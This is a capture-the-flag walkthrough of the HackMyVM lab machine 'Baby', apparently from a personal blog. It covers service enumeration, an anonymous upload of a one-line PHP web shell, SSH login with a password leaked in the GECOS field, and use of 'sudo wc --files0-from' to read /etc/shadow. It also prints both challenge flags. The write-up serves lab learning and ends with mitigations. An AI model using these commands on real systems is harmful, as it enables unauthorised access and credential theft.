---
layout: page
title: "Baby - HackMyVM Writeup"
subtitle: "Complete walkthrough detailing a single-file PHP filemanager upload, a GECOS credential leak, and sudo wc --files0-from as an arbitrary root read on Debian Linux"
permalink: /ctf/writeups/hackmyvm/baby/
platform: hackmyvm
machine_name: "Baby"
difficulty: Easy
os: Linux
---

## 🔍 Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Baby" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Baby</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## 🗺 Attack Path Overview

```mermaid
graph TD
    A["Reconnaissance: port 80 simple php filemanager - anonymous XSRF upload form"] --> B["PHP shell upload via the real front-end contract - www-data RCE"]
    B --> C["PwnKit evaluated - pkexec patched (DSA-5059-1), dead end"]
    C --> D["/etc/passwd GECOS leak: aaa pa**wd -> root"]
    D --> E["Single-credential SSH pivot to aaa"]
    E --> F["sudo (ALL) NOPASSWD: /usr/bin/wc - arbitrary root read via --files0-from"]
    F --> G["/etc/shadow dump + both flags through the root-read oracle"]
```

> [!NOTE]
> This writeup details the complete attack path for the **Baby** machine on the **HackMyVM** platform. Every stage was driven by an exclusive end-to-end Python solver (`hmv_baby_solver.py`) with screenshots rendered from its evidence crate — no off-the-shelf exploit path was required. The "user" flag is root-only as well, so both flags flow through the same `wc` primitive.

---

## 🛰 Phase 1: Reconnaissance & Enumeration

### 1. Host Discovery & Port Scanning

```bash
nmap -sT -Pn -p- -T4 --max-rate 800 --max-retries 1 -oN full_tcp.txt 192.168.100.42
nmap -sT -sV -sC -Pn -p22,80 -oN services_detailed.txt 192.168.100.42
```

#### Open Ports:
- **Port 22/tcp**: SSH - OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
- **Port 80/tcp**: HTTP - Apache httpd 2.4.62 (Debian), no page title

The host is **Debian GNU/Linux 10 (buster)**, kernel `4.19.0-27-amd64` (`#1 SMP Debian 4.19.316-1`, 2024-06-25).

### 2. Web Enumeration

```bash
dirb http://192.168.100.42/ /usr/share/dirb/wordlists/common.txt -S -o dirb_common.txt
```

Only two entries surface:

- `/index.php` - HTTP 200, SIZE 12740 - the application
- `/server-status` - HTTP 403 (Apache default status endpoint)

### 3. The Simple PHP Filemanager

The root document is a **single-file PHP file manager** (`index.php`, 16,552 bytes, owned by `www-data`, mtime 2025-10-12) rendering the familiar *simple php filemanager* UI with:

- **no login** - every action is anonymous;
- an XSRF cookie (`_sfm_xsrf`) issued on page load;
- a multipart upload form carrying `file`, `xsrf` and `do=upload`.

An unauthenticated upload that stores PHP under the web root is a foothold in one request — no exploit chain needed.

---

## ⚡ Phase 2: Foothold - XSRF-Aware Upload

Instead of poking the form blindly, the client (`smf_client.py`) speaks the application's own front-end contract: GET the page, keep the `_sfm_xsrf` cookie and its matching form token, then POST the payload.

Payload `shell.php` (52 bytes):

```php
<?php system($_GET['c']); ?>
```

```
POST /index.php          (multipart/form-data)
fields: xsrf=<token>  do=upload  file=@shell.php
```

```bash
curl -s 'http://192.168.100.42/shell.php?c=id'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### PwnKit - Evaluated and Dead

`pkexec` is SUID on the image, so CVE-2021-4034 is the obvious first candidate to **evaluate before investing in it**. The Debian 10 binary, however, carries the DSA-5059-1 fix:

```
GLib: Cannot convert message: Could not open converter from "UTF-8" to "PWNKIT"
pkexec --version | --help | --disable-internal-agent ...
```

The berdav GCONV memory layout is neutralized. PwnKit is a dead end on Baby — recorded and abandoned, not retried.

### The GECOS Credential Leak

`/etc/passwd` hands over the pivot in the account comment:

```
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
```

The GECOS field of `aaa` literally is the hint: the password is **`root`**. One targeted login follows — no spraying:

```bash
sshpass -p 'root' ssh aaa@192.168.100.42
```

---

## 🔑 Phase 3: Privilege Escalation

### 1. The Single Delegate

```bash
sudo -l
# User aaa may run the following commands on Baby:
#     (ALL) NOPASSWD: /usr/bin/wc
```

One command, NOPASSWD, arbitrary target file. `wc --files0-from=<LIST>` reads `<LIST>` and treats its contents as **NUL-separated filenames**. Text files contain no NUL bytes, so the whole file becomes one pseudo-filename which `wc` fails to open and **echoes back on stderr** — a root-context arbitrary file read.

### 2. Shadow Dump

```bash
sudo wc --files0-from=/etc/shadow
```

All **29 accounts** are returned in a single stderr line (newlines shell-escaped as `'$'\n''`), including every sha512crypt hash: `root`, `welcome`, `aaa`, `bbb`, `ccc`. The dump is preserved as `loot/shadow.txt`.

### 3. Offline Audit - and Why It Ends Here

The hashes were audited offline rather than blindly consumed:

| Account | Result | Notes |
|---------|--------|-------|
| `welcome` | `todd` | cracked from rockyou on CPU john - no sudo, dead end |
| `bbb` | `root` | verified; no additional privilege |
| `ccc` | `root` | verified; no additional privilege |
| `aaa` | (hint) | GECOS already leaked it |
| `root` | **uncracked** | survived rockyou + themed list + best64 + `john --single` |

The root hash survived a ~48-minute john pass over rockyou, a 2,736-candidate themed list and best64 rules — plus `john --single` on the full passwd/GECOS data. The root password is out of offline reach; the `wc` read is confirmed as the intended terminal capability.

### 4. Both Flags Through the Root-Read Oracle

The "user" flag is not user-readable either: `/home/bbb/user.txt` is `root:root` mode `0700`, so even `bbb` is denied. Both flags are read with the same delegate:

```bash
sudo wc --files0-from=/home/bbb/user.txt
# /usr/bin/wc: 'flag{user-b8694d827c0f13f22ed3bc610c19ec15}'$'\n': No such file or directory

sudo wc --files0-from=/root/root.txt
# /usr/bin/wc: 'flag{root-7ed9295c3bdb1aaf2b427b64942b40fb}'$'\n': No such file or directory
```

Because `wc` emits the payload on **stderr**, the solver combines both streams and unquotes the `'$'\n''` joins before writing the artifacts.

---

## 🤖 Automated Exploitation

Two exclusive scripts reproduce the engagement:

- **`hmv_baby_solver.py`** - IP-only chain: filemanager probe → XSRF upload → `www-data` RCE → GECOS regex (`pa\*\*wd -> <pw>`) → paramiko SSH pivot → `sudo -l` → shadow dump → both flags (exit `0` = success, `1` = recon failure, `2` = exploit failure). Artifacts land in `loot/solver_run/`.
- **`baby_shots.py`** - renders the six evidence screenshots headlessly from those artifacts (including the `$'\n'` unquoting).

```bash
python tools/hmv_baby_solver.py 192.168.100.42
# exit code 0 - 29 shadow accounts - both flags recovered
```

---

## 🎯 Key Takeaways & Mitigation

1. **Authenticate the upload endpoint**: an anonymous upload that stores PHP in the web root is immediate RCE. Require authentication, enforce extension allowlists, and never execute PHP from upload directories.
2. **Ignore GECOS is a rule, not a suggestion**: `pa**wd -> root` in `/etc/passwd` is a password leak to every local user. Keep account comments empty of any secret material.
3. **`sudo wc` is an arbitrary file read**: `--files0-from` turns any NOPASSWD `wc` into a root oracle. Delegations that read attacker-named files must be treated as equivalent to `cat` and removed or constrained.
4. **Stop at patched exploits**: PwnKit's DSA-5059-1 fix (`GLib: Cannot convert message`) on Debian 10 makes `pkexec` bait. Verifying the patch state before deploying saves the whole race.
5. **Do not trust file modes by directory**: `/home/bbb/user.txt` being `root:root 0700` shows flag placement can force the root path for both flags — the `wc` primitive is required, not optional.
6. **Hash strength only buys time**: sha512crypt with a non-dictionary root password survives rockyou and themed rules; the machine's real weakness was the capability, not the hash.

---

*Writeup by: vulnquest58 | Date: 16 December 2026*
